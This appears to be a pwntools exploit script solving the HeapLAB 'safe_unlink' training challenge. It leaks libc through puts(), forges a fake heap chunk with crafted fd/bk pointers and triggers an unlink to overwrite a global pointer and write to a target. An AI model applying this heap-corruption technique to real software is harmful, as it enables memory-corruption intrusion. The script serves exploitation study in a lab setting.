#!/usr/bin/python3
from pwn import *

elf = context.binary = ELF("safe_unlink")
libc = ELF(elf.runpath + b"/libc.so.6") 

gs = '''
continue
set solib-search-path /home/huhu/CTF-writeups/pwn/heaplab/HeapLAB/.glibc/glibc_2.30_no-tcache/
'''
def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    else:
        return process(elf.path)

index = 0


def malloc(size):
    global index
    io.send(b"1")
    io.sendafter(b"size: ", f"{size}".encode())
    io.recvuntil(b"> ")
    index += 1
    return index - 1

def edit(index, data):
    io.send(b"2")
    io.sendafter(b"index: ", f"{index}".encode())
    io.sendafter(b"data: ", data)
    io.recvuntil(b"> ")

def free(index):
    io.send(b"3")
    io.sendafter(b"index: ", f"{index}".encode())
    io.recvuntil(b"> ")

io = start()

io.recvuntil(b"puts() @ ")
libc.address = int(io.recvline(), 16) - libc.sym.puts
io.recvuntil(b"> ")
io.timeout = 0.1



info(f"m_array @ 0x{elf.sym.m_array:02x}")

chunk_A = malloc(0x88)
chunk_B = malloc(0x88)

fd = elf.sym.m_array - 0x18
bk = elf.sym.m_array - 0x10
prev_size = 0x80
fake_size = 0x90
edit(chunk_A, p64(0) + p64(0x80) + p64(fd) + p64(bk) + p8(0)*0x60 + p64(prev_size) + p64(fake_size))

free(chunk_B)
edit(0, p64(0)*3 + p64(elf.sym.target))
edit(0, b"Much win")

io.interactive()
